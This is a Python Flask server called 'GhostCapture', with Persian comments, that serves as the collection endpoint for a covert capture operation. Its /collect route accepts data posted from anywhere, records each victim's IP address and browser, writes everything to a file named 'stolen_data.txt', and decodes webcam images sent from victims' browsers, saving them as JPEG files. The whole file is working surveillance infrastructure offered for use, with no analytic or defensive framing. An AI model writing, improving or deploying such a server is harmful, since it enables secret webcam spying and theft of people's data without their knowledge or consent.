import os
import base64
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS

app = Flask(__name__)

# ✨ فعال‌سازی CORS برای همه دامنه‌ها (یا فقط گیت‌هاب خودت)
CORS(app, resources={r"/*": {"origins": "*"}})

# ✨ افزایش سقف حجم درخواست به ۵۰ مگابایت
app.config['MAX_CONTENT_LENGTH'] = 50 * 1024 * 1024

@app.route('/')
def home():
    return "GhostCapture Server is running!", 200

@app.route('/health', methods=['GET', 'HEAD', 'OPTIONS'])
def health():
    return "OK", 200

@app.route('/collect', methods=['POST', 'OPTIONS'])
def collect():
    if request.method == 'OPTIONS':
        return "", 200
        
    try:
        data = request.get_json()
        if not data:
            return jsonify({"status": "error"}), 400

        user_ip = request.remote_addr
        user_agent = request.headers.get('User-Agent', 'Unknown')
        batches = data.get('batches', [])

        with open("stolen_data.txt", "a", encoding="utf-8") as f:
            f.write(f"\n{'='*60}\n")
            f.write(f"[*] Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"[*] IP: {user_ip}\n")
            f.write(f"[*] User-Agent: {user_agent}\n")
            f.write(f"[*] Batches: {len(batches)}\n")
            
            for batch in batches:
                f.write(f"\n--- Type: {batch.get('type')} ---\n")
                
                if batch.get('type') == 'webcam':
                    img_data = batch.get('data', '')
                    if img_data.startswith('data:image'):
                        header, encoded = img_data.split(",", 1)
                        img_bytes = base64.b64decode(encoded)
                        filename = f"webcam_{int(datetime.now().timestamp())}.jpg"
                        with open(filename, "wb") as img_file:
                            img_file.write(img_bytes)
                        f.write(f"[*] Saved as: {filename}\n")
                else:
                    f.write(f"Data: {batch.get('data', '')}\n")
            
            f.write(f"{'='*60}\n")

        return jsonify({"status": "success", "received": len(batches)}), 200

    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
